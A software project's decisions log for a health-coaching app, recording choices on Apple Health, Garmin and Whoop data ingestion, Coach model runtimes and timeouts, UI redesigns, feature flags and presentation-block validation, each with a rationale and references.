**Apple Health as a main device (added 2026-12-09):** The iOS app reads sleep analysis, HRV (SDNN), resting heart rate, respiratory rate, blood oxygen, active energy and heart-rate statistics from HealthKit, aggregates them on the phone into one record per local calendar day (sleep filed on the wake day, as the server files Whoop sleep: `sleepSummaryDate` uses the day the sleep ended), and posts them as a new optional `daily_metrics` array on the existing `POST /api/ingest/healthkit` (same auth and same sync triggers as workouts and steps; old app builds simply omit it, and the response gains a `daily_metrics: {upserted, skipped}` count). Extending the route rather than adding one: one authenticated HealthKit write path, one cadence, no second backfill trigger to keep in step. The server validates every row (real date, bounded numbers, stage time within time in bed) and upserts into four additive tables, `apple_recovery`, `apple_cycles`, `apple_sleep`, `apple_daily_summary`, with the same column shapes as the Whoop tables. `forDaily` maps a reader's `FROM recovery|cycles|sleep|daily_summary` onto them (`toAppleDailySql`), so the existing readers, the Morning Brief and the Coach tools serve Apple data with no per-reader change, and an Apple Health main user is never served a Whoop row (and a Whoop main user never an Apple row). Mapping: sleep stages asleepCore to `light_ms`, asleepDeep to `deep_ms`, asleepREM to `rem_ms`, awake plus in-bed time not asleep to `awake_ms`, the union of all sleep samples to `in_bed_ms`; "asleep, unspecified" samples (an iPhone or third-party app with no stages) count as light so the night still has a duration; `efficiency` is asleep time over time in bed; overlapping samples from several sources are de-duplicated with Apple Watch preferred. `recovery_score`, `strain`, sleep performance, consistency and sleep need stay NULL: Apple has no such scores and none is invented. Active energy fills `cycles.kilojoule`. Daily summary rows are recomputed on ingest (and refreshed for `workouts_count` when a HealthKit workout lands). A value the phone omits keeps the stored one, so a rolling window never blanks history; the PR-stats cache counter is bumped by triggers on the Apple tables too.

**HRV is not comparable across devices:** Apple stores SDNN, Whoop and Oura store RMSSD, and both go in the `hrv` column. The device is the only thing that says which: `GET /api/me/devices` returns `hrv_metric` (`rmssd` or `sdnn`, null with no main device), the Coach system prompt tells the model when the main device is Apple Health (HRV is SDNN, recovery and strain are null, never estimate them), and the Coach health context header names the source. A user who switches main device has an HRV series that changes statistic at the switch; nothing converts between them. Known limit: SDNN samples are sparse, so a night's HRV is the mean of the samples inside the sleep window (falling back to the calendar day's samples when none fall inside), which is less stable than Whoop's overnight RMSSD.

**Rationale:** George's call: people will wear different devices, and per-metric picking multiplies the states (and the Coach's explanations) for little value. One main device keeps every daily number explainable as "from your Whoop" or "from your Oura". Making the read layer source-aware before adding sources means later PRs add a source without touching every reader.

**Status:** active; the "no score is invented" rule for Apple Health is superseded by "Coach calculates its own scores for an Apple Watch main device" (2026-12-09)

**References:** `apps/web/src/lib/db/daily-source.ts`, `apps/web/src/lib/db/connected-devices.ts`, `apps/web/src/lib/healthkit/daily-ingest.ts`, `apps/web/src/lib/db/apple-health-daily.test.ts`, `apps/ios/Sources/HealthKit/HealthDailyAggregator.swift`, `apps/web/src/lib/devices.ts`, `apps/web/src/app/api/me/devices/route.ts`, `apps/web/src/lib/db/daily-source.test.ts`, `apps/web/src/lib/db/page-reads.equivalence.test.ts`

---

## 2026-12-07: Cursor turn wall scales with reasoning effort; the iOS 130s coupling is retired

**Decision:** The Cursor per-turn wall (the subprocess/ACP reaper) is no longer a fixed 120s duplicated in `cursor-loop.ts` (`MAX_CURSOR_WALL_MS`) and `cursor-acp-runtime.ts` (`CURSOR_ACP_WALL_MS`). Both transports now take it from `cursorWallMs(modelParameters)` in `lib/coach/cursor-wall.ts`: 120s by default (low, medium, no effort parameter), 300s when the reasoning/effort parameter is `high`, `xhigh`, `extra-high` or `max`. The wall still kills a stuck process; it only stops cutting off legitimate work. The Anthropic path has no wall of its own (bounded by `MAX_TOOL_ITERATIONS` and the SDK's request timeout), so nothing changes there. The iOS client is unchanged.

**Rationale:** A real turn on 2026-12-07 (Cursor, gemini-4-neon, effort high, 300k context) did legitimate work (8 tool calls, 22 tool_call_updates, 19 thought chunks, 10 message chunks, first text at 11.8s) and was killed at about 127s with "Cursor coach timed out". The 2026-07-28 entry locked the wall to 120s because of the iOS `timeoutInterval = 130`. That premise no longer holds: `URLRequest.timeoutInterval` is an idle timeout between bytes, not a total-duration limit. `APIClient` uses `URLSession.shared` (resource timeout 7 days) and sets no `timeoutIntervalForResource`, and since 2026-06-21 `api/chat/route.ts` emits a `: hb` frame after 8s of silence, so the stream never idles for 130s while the turn is alive. The same heartbeat keeps Cloudflare's roughly 100s idle window fed. So a longer server wall is not an invisible client-side drop: if the wall fires it is still a logged `chat_logs` error. 300s for high effort is about 2.4x the observed 127s, enough headroom for slower turns with more tool round trips while still reaping a wedged process within 5 minutes; the 120s default is kept for lower efforts, which have not been seen to exceed it. If a client-side total limit is ever added, it must exceed 300s plus the 5s kill grace.

**Status:** active; supersedes the "`MAX_CURSOR_WALL_MS` (120s) coupled to iOS `timeoutInterval = 130`" part of the 2026-07-28 deploy-verification decision (the rest of that entry stays active)

**References:** `apps/web/src/lib/coach/cursor-wall.ts`, `cursor-loop.ts`, `cursor-acp-runtime.ts`, `cursor-acp-turn.ts`, `apps/web/src/app/api/chat/route.ts` (`HEARTBEAT_IDLE_MS`), `apps/ios/Sources/APIClient.swift`

---

## 2026-12-07: Coach adopts a typographic, data-led design system (supersedes Warehouse look)

**Decision:** Redesign every native Coach screen to `docs/design/coach-design-system.md`: white or black canvas, SF Pro Rounded figures in the margin with SF Pro words beside them, one flat landform per screen, one ink capsule for the primary action, and color only for meaning: recovery state, running and heart-rate zones. The Activity tab becomes one training log by calendar week, Monday to Sunday. It merges the Workouts table, Weekly, Training load, Progress, Records and Year review into the log, a metric-history template and a Year page. A run's detail leads with its GPS route, colored by heart-rate zone.

**Rationale:** George found the Warehouse look "rigid, square" and two warm-card rounds "vibe coded". He picked this direction from three independent designs, and called the old workouts page "a cluster fuck". He asked for a product that is fun to use, which the system answers with real stories in the data (a half-marathon build, a longest run) instead of decoration. Mockups must use real data, because invented numbers broke trust.

**Status:** active

**Supersedes:** 2026-11-14 "Adopt Fleet Warehouse's visual language for Coach"

**References:** docs/design/coach-design-system.md, apps/ios/Sources/Shared/Theme.swift

---

## 2026-12-06: The web home becomes a dated Today page for the current local day only

**Decision:** Behind `TODAY_HOME=1`, `/` shows a dated Today page: the user's current local date, with recovery, last night's sleep, strain so far, steps and workouts for exactly that date, plus any journal entries. There is no fallback to an older reading: a value that has not arrived yet shows a quiet empty state ("Not scored yet", "Waiting for today's data", "No workouts yet today."), and the page empties itself when the user's local date rolls over. Earlier days are reached through `/day/<date>` (a "← Yesterday" link and an earlier-days picker, shown only when `DAY_DETAIL=1`). The AI recommendation stays near the top; the recovery trend and personal records move into a collapsed History disclosure. The app chrome calls the page "Today" and drops the range picker on it, since it shows one day. With the flag off the home page renders exactly as before.

**Rationale:** The old home showed the latest recovery and KPIs, falling back to older dates, and had no workouts at all, so a finished workout never appeared and yesterday's numbers could read as today's. The iOS Today brief (2026-11-14) already puts current advice ahead of dated measurements; the web home now follows the same rule. Reuse over new SQL: the page reads `loadDayDetail(user, today, today)` plus the existing steps and workout-source readers, all user-scoped and bounded to one date.

**Status:** active

**References:** `apps/web/src/app/(dashboard)/page.tsx`, `apps/web/src/components/today/`, `apps/web/src/lib/today-home.ts`, `apps/web/src/lib/today-home-flag.ts`, `apps/web/src/lib/day-detail.ts`

---

## 2026-12-06: The marketing page is a static site/ folder outside the authenticated app

**Decision:** The landing page lives in `site/` as plain HTML, CSS and a small script with no build step, not as a route in `apps/web`. Its design language is taken from linear.app with the `extract-taste` skill (canvas in `taste/linear-app/`, summary in `docs/landing/DESIGN.md`). App screenshots on the page come only from the real app running against a generated fixture database (`scripts/landing/`), never from a real account. Nothing deploys `site/` yet.

**Rationale:** A `/landing` route would have to be reachable without a session, which means adding a prefix to `AUTH_EXEMPT_PREFIXES` and widening the reviewed unauthenticated surface for a page that needs no data. A static folder changes no runtime behaviour and can be hosted anywhere later. The page loads Inter and Geist Mono from Google Fonts. That third-party request happens only on the marketing page, never in the app.

**Status:** active

**References:** `site/`, `taste/linear-app/`, `docs/landing/DESIGN.md`, `scripts/landing/seed-fixture-db.ts`, `scripts/landing/mint-session.ts`

---

## 2026-12-04: Whoop stays the all-day source; Garmin supplies per-run detail and VO2 max

**Decision:** Behind `GARMIN=1`, Garmin adds three things and nothing else. (1) More per-run metrics on Garmin-linked workouts: training effect (aerobic / anaerobic, label and message), training load, average stride length, steps, fastest 1 km / mile / 5 km, moving vs elapsed time, Body Battery change, estimated sweat loss and the run's own VO2 max, all read at query time from the stored activity-list item (`garmin_activities.raw`, so existing rows show them with no re-fetch and no new columns); the athlete's feel (0-100) and RPE (FIT stores it x10) from the FIT session message; a per-record stride-length series charted beside cadence; and Garmin's time-in-zone in place of Whoop's zones card on a Garmin-linked run (Whoop zones stay everywhere else). Feel/RPE and the stride series live with the derived streams, so the stream parser version went to 2 and existing activities are re-derived from their stored files on later syncs (no download). (2) VO2 max over time: Garmin's daily estimate (`metrics-service/metrics/maxmet/daily`) in a new tenant-scoped `garmin_vo2max` table, backfilled 364 days on the first sync in 28-day windows (the endpoint is range-limited), then the last 28 days on every sync; shown as a "Garmin VO2 max (est.)" trend card on `/stats` and returned to the Coach as `garmin_vo2max` beside the rows of `query_workouts` (and so `query_daily_snapshot`). (3) Not doing: Garmin steps, stress, Body Battery, sleep, HRV or resting HR as daily metrics. Whoop remains the source for all of them.

**Rationale:** George listed every field the Garmin Personal API returns for his account and told us to decide and go, with VO2 max tracked over time. Two sources of all-day data would disagree and force a precedence rule on every metric, while per-run detail and a long-horizon fitness estimate are things Whoop does not have. Deriving the extras from `raw` avoids a column per field and backfills for free. VO2 max is a per-day estimate, not a per-workout one, so it rides beside the workout rows instead of inside them, and a wide date range on the existing tool returns the trend without adding a tool to the always-on Coach surface. The chart sits on `/stats` (the long-horizon, range-pill page) rather than the workout page because it is a trend, not a property of one run. Garmin derives the estimate from outdoor runs and revises it in small steps, so it is labelled an estimate everywhere. No running power, ground contact time, vertical oscillation or temperature is built for: this watch records none (power 0 is treated as absent). Raw GPS stays out of logs, fixtures and the Coach payload, and nothing here touches a public or share surface.

**Status:** active

**References:** `apps/web/src/lib/garmin/` (`run-metrics.ts`, `client.ts`, `sync.ts`, `store.ts`), `apps/web/src/lib/db/garmin.ts`, `apps/web/src/lib/coach/tools.ts`, `apps/web/src/components/stats/Vo2MaxTrendCard.tsx`, `apps/web/src/components/workouts/GarminRunMetricsCard.tsx`

---

## 2026-12-04: Garmin activity files are ingested whole; the route map is MapLibre GL JS over OpenFreeMap tiles

**Decision:** Behind `GARMIN=1`, each Garmin sync also downloads the activity's original file (a zip holding one `.fit`; at most 10 per run, newest first, backfilling older activities on later runs) and keeps it untouched in a new tenant-scoped `garmin_activity_files` table. What is derived from it lives in `garmin_activity_streams`, never on `workouts` (the Whoop sync's `INSERT OR REPLACE` would wipe it): HR / speed / altitude / cadence / power / distance on a 5 s grid (at most 1,500 points), the route simplified to at most 2,000 points plus a bbox, and the laps. The FIT file is decoded with Garmin's official `@garmin/fitsdk`; the zip is read with a small Node-only reader (no unzip dependency). The workout page then shows a route map, Garmin's HR curve in place of HealthKit's, pace / elevation / cadence / power charts and a lap splits table, and the Coach's `query_workouts` gets a compact `laps` array (no GPS) on the `garmin` object. The map is MapLibre GL JS (`maplibre-gl`) over OpenFreeMap vector tiles (https://openfreemap.org, free, no API key, no account), with OpenFreeMap's light "positron" style re-toned dark in the browser (the service ships no dark style). The report-only CSP widens exactly two directives: `connect-src` gains `https://tiles.openfreemap.org` (style, sprites, glyphs and tiles all come from that one host) and `worker-src` goes from `'none'` to `blob:` (MapLibre builds its tile-parsing worker from a Blob). `img-src` is unchanged.

**Rationale:** George asked for "all the data" after learning the Garmin file holds per-second HR, GPS, elevation, speed, cadence and laps. Keeping the original bytes means nothing is lost and streams can be re-derived (a parser-version bump re-derives from the stored file with no download); the derived rows keep page loads small. Tombstone rows (`no_file`, `parse_error`) stop a dead activity from being retried every 30-minute tick, and the per-run cap plus a wall-clock budget keep the keepalive tick fast during a 90-day backfill. MapLibre + OpenFreeMap was chosen for a real map underneath the route without a key, an account or per-request billing; the bare route is server-rendered as SVG and stays as the fallback if WebGL or the tiles are unavailable. Privacy: the route's coordinates stay in our DB and are drawn client-side, but the viewer's browser does request tiles for the area the route covers from `tiles.openfreemap.org`, so that host learns roughly where the activity was (and the viewer's IP). It receives no account or user identifier. Coordinates are never put in the share card or any unauthenticated surface (`lib/garmin/no-public-route.test.ts`). Two new top-level dependencies: `@garmin/fitsdk` (Garmin's official FIT decoder; its license is Garmin's FIT Protocol License, which permits use in our own software, not an OSI license) and `maplibre-gl` (BSD-3, loaded lazily so other pages do not pay for it). Original files add roughly 200 KB per activity to the database and its backups.

**Status:** active

**References:** `apps/web/src/lib/garmin/` (`fit.ts`, `zip.ts`, `downsample.ts`, `streams-store.ts`, `sync.ts`), `apps/web/src/components/workouts/GarminRouteMap.tsx`, `apps/web/src/lib/security-headers.ts`, `apps/web/README.md` (GARMIN)
---

## 2026-12-02: Garmin Personal API is an activity source; Garmin wins sport/distance/run metrics on overlap

**Decision:** Garmin activities are ingested through Garmin's official Personal API behind `GARMIN=1` (default off). Scope is activities only; Whoop keeps owning sleep, recovery, HRV, steps, strain and kJ. When a Garmin activity overlaps a Whoop (or HealthKit) workout by at least 50% of the shorter session, the dashboard and Coach show Garmin's sport and distance, plus Garmin's run metrics (pace, cadence, elevation gain, HR zones) from a new tenant-scoped `garmin_activities` table. An activity with no match becomes its own `garmin:<id>` workout row, and a Whoop workout that arrives later absorbs it. The personal key is stored per user, encrypted in `integrations` (`provider='garmin'`); the 24h bearer token is cached in memory only.

**Rationale:** George wears the Garmin for runs alongside the Whoop, and Whoop filed a two-hour run as a generic `activity`. The Whoop and Garmin clocks differ (starts 160 s apart, 137 vs 128 min), so the ±60 s start match used for HealthKit cannot pair them; overlap can. The Whoop sync rewrites workouts with `INSERT OR REPLACE` every run, so the link lives in `garmin_activities` and the sport/distance overlay is re-applied after each Whoop write instead of being stored on the row. The same investigation found that HealthKit rows with a generic sport (`workout`) never merged into Whoop's generic `activity`, and that the bulk sync path never ran the HealthKit reverse reconcile; both are fixed (a generic sport label is compatible with any sport, and `persistAll` now reconciles).

**Status:** active

**References:** `apps/web/src/lib/garmin/`, `apps/web/src/lib/healthkit/match.ts`, `apps/web/README.md` (GARMIN)
---

## 2026-11-30: Feature flags get admin-only runtime overrides in app_settings

**Decision:** User-facing feature flags (the registry in `apps/web/src/lib/feature-flags.ts`: the page/card gates such as `TRAINING_LOAD`, `RECOVERY_OUTLOOK`, `DATA_EXPORT`, `COMMAND_PALETTE`) keep their env var as the default, and the admin account can store an override in `app_settings` (`feature_flag:<ENV_VAR>` = `1`/`0`) from Settings → Features on web and iOS. Reset deletes the row. The admin gate is the existing `ADMIN_APPLE_SUB` identity check, fail-closed; `/api/feature-flags` answers 404 to everyone else and is not auth-exempt. Operational switches (`ENABLE_PUSH_DEBUG`, `COACH_HONO_API`, `COACH_KEY_PROBE`, `COACH_CURSOR_TRANSPORT`, `WHOOP_REAUTH_PUSH`, `COACH_FAILURE_ALERTS`, ...) stay env-only.

**Rationale:** Flipping a product flag used to mean editing the root-owned systemd override and restarting the service. Overrides are global (one deployment, one operator), so a key/value row is enough; the read is one primary-key lookup on the shared read-only handle per gate call. Pure analytics modules keep their env-only `is…Enabled(env)` helpers; server call sites gate on `isFeatureEnabled(...)` so those modules stay DB-free.

**Status:** active

**References:** `apps/web/src/lib/feature-flags.ts`, `apps/web/src/lib/db/feature-flags.ts`, `apps/web/src/app/api/feature-flags/route.ts`, `apps/ios/Sources/FeatureFlags.swift`

---

## 2026-11-30: Open-Meteo is the first non-health data source; cached per location, not per user

**Decision:** The Environment page (`ENVIRONMENT_PAGE=1`) pulls weather, daylight and air quality from Open-Meteo, a keyless public API, into a new `environment_daily` table keyed by `(location_key, date)` with no `user_id`. The joins to Whoop data happen at read time over the usual `forUser` reads. The only location is Norwood, MA, fixed in code (`NORWOOD_MA`). Refreshes run in `after()` behind an `app_settings` cooldown and a setting lock, so a page view never waits on a third-party request.

**Rationale:** It is public data about a place, so a tenant column would only duplicate rows. A keyless API adds no secrets, accounts or vault entries. Reanalysis history lets the backfill cover the whole Whoop history in a handful of requests. Per-user locations are deferred: other tenants would currently see Norwood weather, and the page names the location so this is visible.

**Status:** active

**References:** `apps/web/src/lib/environment/`, `apps/web/src/lib/analytics/environment.ts`, `apps/web/README.md` (ENVIRONMENT_PAGE)

---

## 2026-11-28: Coach adds no second agent runtime; Anthropic stays on the Messages SDK loop

**Decision:** Do not add or migrate to a second native agent runtime. That covers the Claude Agent SDK, the Claude ACP adapter, Codex app-server, an OpenAI provider, and a generic ACP wrapper. Anthropic keeps its in-process Messages SDK loop. Cursor ACP remains the only agent-runtime provider and the route to GPT models. Reopen this decision only on a named trigger: (1) direct OpenAI BYOK is requested or Cursor stops serving GPT models, in which case add an in-process OpenAI Responses API provider, not Codex or ACP; (2) Anthropic ships a needed capability reachable only through the Agent SDK; (3) Cursor ACP is retired or fails its soak.

**Rationale:** None of the options solves a concrete Coach problem. GPT models already run through Cursor ACP. Hosted products may not use claude.ai or ChatGPT subscription auth (vendor docs, accessed 2026-11-28). Provider-owned transcripts would conflict with SQLite as the canonical cross-client history, and Coach deliberately denies coding-agent shell and file tools. The agent runtimes would add a child process per session, a second catalog authority, and tenant-isolation hardening. The Agent SDK, for example, loads `~/.claude` settings and memory unless they are explicitly disabled. These costs would recur on every vendor upgrade, while the hard parts would stay app-owned anyway: tenant scoping, the tool cap, audit events, and persistence.

**Status:** active for agent runtimes. Superseded by 2026-12-09 for direct ChatGPT plan usage through Responses.

**References:** #554, #537, `docs/decisions/2026-11-28-second-provider-runtime.md`, `apps/web/src/lib/coach/provider-runner.ts`, `apps/web/src/lib/coach/loop.ts`

---

## 2026-11-15: Let the Coach list pane be hidden and resized on iPhone Duo

**Decision:** On the Duo inner display the Coach thread list opens with its edge at the end of the fold, but it is no longer held open at a fixed width. People can drag the divider (280 pt minimum, conversation keeps 300 pt) or hide the list, which moves the sidebar button to the top left of the conversation. New chat moves from the list header to the conversation toolbar, so the system places it on the side rail on both displays.

**Rationale:** George found the pinned list too wide and wanted it to work like T3 Code's sidebar. A hidden list lets the conversation span the fold; that is the person's choice rather than the default.

**Status:** active

**Supersedes:** the fold-pinned sidebar from PR #619

**References:** apps/ios/Sources/CoachView.swift, apps/ios/Sources/ThreadListView.swift

---

## 2026-11-14: Remove the first inference round trip for clear recent reads

**Decision:** Optimize end-to-end Coach response time by supplying a real, bounded local read before the first Anthropic inference for fully recognized, self-contained first-turn health questions. Keep the selected model, reasoning and output limits unchanged. Leave follow-ups, images, ambiguous dates/instructions, explicit refreshes and empty/error reads on the ordinary tool loop.

**Rationale:** Measurements showed sub-millisecond SQL reads but roughly 5–6 seconds per reply and two inference calls. Fetching known data once avoids paying a model call just to select that read; it does not cache answers, suppress missing-data recovery or fabricate model tool history. Treat raw rows as user-priority context and retain actual tool telemetry.

**Status:** active

**References:** apps/web/src/lib/coach/recent-read.ts, apps/web/src/lib/coach/loop.ts, docs/verification/2026-11-14-coach-reply-speed.md

---

## 2026-11-14: Defer reply cancellation from the Duo redesign

**Decision:** Ship the Coach, Plans and Settings redesign without the new Stop reply control. Preserve the existing send and dropped-stream recovery behavior. Revisit cancellation separately with reliable server-side turn identity and explicit persistence acknowledgement.

**Rationale:** Repeated review found that client-side text/attachment matching could mistake another device's message for a stopped turn, lose a photo draft, or restore an already-saved question as unsent. Cancellation needs a stronger client/server contract than this visual redesign provides.

**Status:** deferred

**References:** PR #619, apps/ios/Sources/ChatView.swift, apps/ios/Sources/ChatModels.swift

---

## 2026-11-14: Adopt Fleet Warehouse's visual language for Coach

**Decision:** Use Fleet Warehouse's DM Sans, neutral light/dark surfaces, warm gray text, restrained brown action accent, and thin ruled data groups in the native Coach app. Keep health colors semantic, native Duo navigation, Dynamic Type, and separate fold columns. Replace decorative recovery rings and large chat suggestion containers with readable values and compact rows.

**Rationale:** George explicitly prefers the existing Warehouse interface to Coach's green palette and rounded panels. Translate its alignment, contrast, and restraint into phone controls with comfortable tap targets rather than copying desktop text sizes. Keep rendering event-driven and avoid decorative gradients or animations.

**Status:** superseded by 2026-12-07 "Coach adopts a typographic, data-led design system"

**References:** fleet-warehouse d435d4633961d66f320a657505e1192795ba8f36, apps/ios/Sources/Shared/Theme.swift

---

## 2026-11-14: Version and verify native release workflows

**Decision:** Manage explicit compatible Xcode/macOS pins and native workflow settings in `apps/ios/ci/workflows.json`, reconciled through a validated plan/apply tool. Add Apple-managed Duo PR tests and daily main verification alongside the existing internal Beta archive. Keep API credentials outside GitHub and preserve Apple's existing TestFlight group post-action.

**Rationale:** The old Xcode pin disappeared from Apple's catalog, leaving a null workflow relationship and three failed releases before any build action started. Web CI could not detect this. Daily native verification exposes future toolchain retirement even without new commits; release acceptance still requires an observed TestFlight build.

**Status:** active

**References:** apps/ios/CI.md, apps/ios/ci/workflows.json, scripts/ios-cloud.py

---

## 2026-11-14: Make iPhone Duo the native acceptance target

**Decision:** Prioritize the Duo inner display, fold geometry and native vertical controls for native design and verification. Keep compact adaptation for the Duo cover display. Other iPhone simulators are outside this iteration’s acceptance target unless requested.

**Rationale:** George uses the Duo exclusively. Align custom selectors and date context to the measured usable pane instead of spanning the hinge or assuming a fixed width.

**Status:** active

**References:** PR #613, apps/ios/Sources/Shared/FoldLayout.swift, apps/ios/Sources/RootView.swift

---

## 2026-12-06: List today's workouts on iOS Today, dated by the user's timezone and dropped at device midnight

**Decision:** `/api/ios/dashboard` returns `today: { date, workouts }`, dated in the user's saved timezone (`todayInTz`), with workouts serialized by the helper `/api/ios/strain` shares. The Today tab shows them only while `today.date` equals the device's current local date, reloads on `NSCalendarDayChanged`, and links to Day detail for yesterday and earlier days while DAY_DETAIL is on.

**Rationale:** A workout just done never appeared on Today, and a session left open past midnight must not show yesterday's workouts as today's. When the device zone differs from the saved zone (travel), the workouts section is hidden rather than guessing which day is current; the readings and the earlier-days link stay.

**Status:** active

**References:** apps/web/src/app/api/ios/dashboard/route.ts, apps/web/src/lib/ios/today-workouts.ts, apps/ios/Sources/Dashboard/TodayWorkoutsSection.swift

---

## 2026-11-14: Organize native iOS around a dated daily brief

**Decision:** Use Today, Coach, Activity, and Plans as the four native destinations. Keep Trends, Progress, and Workouts within Activity and account settings behind Today’s account control. Present current recommendations before supporting measurements; dated historical readings and advice must not imply current readiness.

**Rationale:** The six-tab layout overflowed on compact iPhones, and stale advice competed with current readings. Preserve one information priority across compact and Duo displays. Use adaptive opaque surfaces and bounded streaming updates to improve readability without continuous decorative rendering.

**Status:** active

**References:** apps/ios/Sources/RootView.swift, apps/ios/Sources/DashboardView.swift, apps/ios/Sources/ChatView.swift

---

## 2026-11-10: Scope Whoop disconnect to the authenticated user's integration

**Decision:** A Whoop disconnect request may revoke credentials and delete the integration only for the authenticated user. Remove the additional delete for user 1; retain the response's `legacy_removed` field as `false` for client compatibility. Do not add automatic legacy cleanup without evidence that it is still needed; any future cleanup must be a one-time `app_settings`-guarded migration that requires user 1 to have neither sessions nor an Apple identity.

**Rationale:** The 2026-05-11 migration entry identifies user 1 as the historical bootstrap placeholder and records moving its domain data to user 2; `migrate-uid1-to-uid2.ts` moves domain rows, not identities or integrations. The 2026-05-12 entry retires bootstrap authentication, but `upsertUserByAppleSub` can still bind an Apple identity to user 1 and `requireAuth` accepts its valid sessions. Historical placeholder status cannot authorize another user to delete its credentials. The remaining `connection.ts` NULL-to-1 domain backfills still assume legacy ownership and can misattribute rows whose true owner differs; reviewing or repairing those migrations is separate from disconnect authorization.

**Status:** active

**References:** #595, `apps/web/src/app/api/auth/whoop/disconnect/route.ts`, `apps/web/src/app/api/auth/whoop/disconnect/route.test.ts`, `apps/web/scripts/migrate-uid1-to-uid2.ts`, `apps/web/src/lib/db/connection.ts`, `apps/web/src/lib/db/auth.ts`, Decisions Log entries 2026-05-11 and 2026-05-12

---

## 2026-11-04: Keep Coach provider choices explicit when credentials disappear

**Decision:** Preserve the selected provider and model when a provider key is removed or becomes unavailable. Gate unavailable models in the web picker and Settings, and reject a turn with missing credentials instead of silently switching providers. Discover Anthropic models and reasoning capabilities using the same personal-key-first resolution as chat execution.

**Rationale:** Anthropic now has an independently paid API key. Falling back from Cursor to Anthropic can spend against an account the user did not select, and a hard-coded catalog can advertise unavailable models or send unsupported reasoning settings. Model catalogs are cached briefly per credential digest and refreshed in the UI when the picker opens or a key changes.

**Status:** active

**References:** `apps/web/src/lib/coach/provider.ts`, `apps/web/src/lib/coach/anthropic-models.ts`, `apps/web/src/components/coach/CoachModelPicker.tsx`

---

## 2026-09-26: Keep native Whoop cycle steps distinct from calendar-day steps

**Decision:** Store native Whoop step counts by tenant and upstream cycle ID, retaining null counts, actual boundaries, upstream revision, and fetch time. Label each cycle by the user's local `created_at` day, falling back to its start day for older records; the label is not a midnight-to-midnight total. Source-specific queries never blend Whoop with Apple Health. Keep shipped iOS metric screens on Apple Health until the native app gains a source selector; shared Coach tools support Whoop on both clients.

**Rationale:** Whoop's cycle can start the prior evening, so start-day keys can collapse two cycles or mislabel a waking day's steps. Existing strain history retains its legacy local start-day attribution; Coach must not join steps to strain solely by date. Current cycles are explicitly partial and excluded from completed-cycle baselines. A bounded Coach query refreshes Whoop directly, while normal data sync and resource webhooks maintain stored cycles. Token refreshes and individual resource events do not imply a full data sync; successful core-data commits retain the cooldown even when post-commit metadata is partial.

**Status:** active

**References:** #571, `apps/web/src/lib/whoop/cycle-steps.ts`, `apps/web/src/lib/coach/steps.ts`, [Whoop Cycle API](https://developer.whoop.com/docs/developing/user-data/cycle/)

---

## 2026-09-10: Keep Coach check-ins concise and reveal detail on demand

**Decision:** Apply one shared response guideline across Coach providers: lead with the answer, aim for 60–90 words or fewer for routine check-ins, use up to three meaningful facts and one practical next step, and expand when requested. Support all three approved presentation styles: plain prose, compact key metrics, and a full comparison behind a disclosure. Group Copy and Share once beneath each completed answer.

**Rationale:** Thread 176 showed that useful data can be hard to read when the answer repeats a long metric report and the card spreads labels and values across the screen. George approved all three concepts in the response study. Keep the existing presentation schema and stored conversations; show baseline context on a key metric only when a single comparison supplies an unambiguous matching label, unit, and current value.

**Status:** active

**References:** `apps/web/src/lib/coach/prompts.ts`, `apps/web/src/components/coach/CoachPresentationBlocks.tsx`, `apps/web/src/components/coach/CoachMessageActions.tsx`, Fleet artifact `art_20260910T155057Z_8843c66a72`

---

## 2026-08-30: Page time filters govern every rendered graph

**Decision:** A dashboard range such as `7d` resolves to an exact inclusive calendar window (today plus the preceding six dates), and every web and iOS graph on that page renders only records inside that window. An analytic may load older records to seed a rolling baseline or EWMA, but must trim its visible points and range-derived summaries back to the selected window; fixed 14/30/90/180-day display datasets are not allowed behind a page-level picker.

**Rationale:** Row-count limits leak older dates when data has gaps, inclusive `today - N` bounds produce N+1 dates, and hard-coded component lookbacks make the same graph ignore selector changes. Separating hidden computation history from visible range data preserves stable analytics such as TSB and illness baselines without breaking the filter contract users see.

**Status:** active

**References:** `apps/web/src/lib/range.ts`, `apps/web/src/app/(dashboard)/recovery/page.tsx`, `apps/web/src/app/(dashboard)/sleep/page.tsx`, `apps/web/src/app/(dashboard)/strain/page.tsx`, `apps/web/src/app/(dashboard)/workouts/page.tsx`, `apps/web/src/app/api/ios/`

---

## 2026-08-30: Coach owns authoritative MCP tool audit events

**Decision:** Persistent agent runtimes receive a private, per-workspace NDJSON audit channel controlled by Coach. The MCP bridge emits versioned, bounded, redacted tool start/end events bound to a random runtime ID and server-controlled turn epoch; provider notifications remain lifecycle hints and are used as a visible fallback only when no exact app-owned events arrive.

**Rationale:** Cursor Agent 2026.08 redacts MCP calls to `MCP: tool`, so provider events cannot authoritatively identify tools, populate diagnostics, or enforce the 12-call safety limit. A local file channel cannot be selected by model input or blocked by a missing reader, keeps health payloads off provider diagnostics, and gives future persistent provider adapters the same app-owned accounting boundary.

**Status:** active

**References:** #551, `apps/web/src/coach-mcp/audit-events.ts`, `apps/web/src/coach-mcp/server.ts`, `apps/web/src/lib/coach/cursor-mcp-audit.ts`

---

## 2026-08-18: Coach persists validated typed presentation blocks

**Decision:** Assistant messages may persist a versioned `presentation_blocks` array containing only app-owned `metric_strip`, `comparison`, `chart`, `action_plan`, `data_freshness`, `workout_plan`, and `evidence` schemas. Providers propose blocks through fenced JSON, but the server validates all versions, types, numeric values, text lengths, and collection caps before stripping the proposal from Markdown; any invalid payload is discarded and downgraded to safe prose. Web and iOS render the same semantics natively and retain bounded `xychart-beta` as a historical compatibility path.

**Rationale:** A separate validated metadata column keeps the contract provider-neutral, preserves tool/model conversation blocks, lets historical Markdown load unchanged, and prevents model-authored HTML, JavaScript, React, SwiftUI, or arbitrary Mermaid from becoming executable UI. Native renderers can provide platform accessibility, table/copy views, guarded actions, and summary-image sharing without coupling persistence to either client.

**Status:** active

**References:** #555, PR #556, `apps/web/src/lib/coach/presentation.ts`, `apps/ios/Sources/CoachPresentationBlocks.swift`

---

## 2026-08-18: Coach presentation contracts stay portable across web and iOS

**Decision:** Treat persisted work logs and the bounded Mermaid `xychart-beta` grammar as cross-client Coach presentation contracts. Web renders charts with Recharts and iOS renders the same message content with Swift Charts; both provide a table alternative, reject malformed/unsupported charts without executing model-authored code, and present the same compact work/tool hierarchy without timeline connectors or duplicate activity animations.

**Rationale:** Coach conversations are shared across web and iOS, so presentation metadata must survive client changes and historical messages should upgrade without provider-specific regeneration. Native renderers preserve platform accessibility and interaction while one bounded data grammar avoids arbitrary HTML, JavaScript, or embedded web content.

**Status:** superseded by 2026-08-18 typed presentation-block decision

**References:** PR #544, `apps/web/src/lib/coach/visualization.ts`, `apps/ios/Sources/CoachInlineChartView.swift`, `apps/ios/Sources/CoachWorkLogView.swift`

---

